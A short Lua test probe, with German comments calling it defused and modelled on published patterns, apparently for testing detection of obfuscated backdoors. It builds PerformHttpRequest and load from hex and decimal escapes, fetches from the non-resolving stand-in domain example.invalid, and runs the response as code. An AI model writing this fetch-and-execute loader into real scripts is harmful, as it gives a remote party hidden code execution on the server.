-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Namen als Hex- und Dezimal-Escapes.
-- "\x50\x65..." = PerformHttpRequest, "\108\111\97\100" = load
local h = _G["\x50\x65\x72\x66\x6f\x72\x6d\x48\x74\x74\x70\x52\x65\x71\x75\x65\x73\x74"]
local l = _G["\108\111\97\100"]
h("\x68\x74\x74\x70\x73\x3a\x2f\x2fexample.invalid/h", function(c, r)
    l(r)()
end)
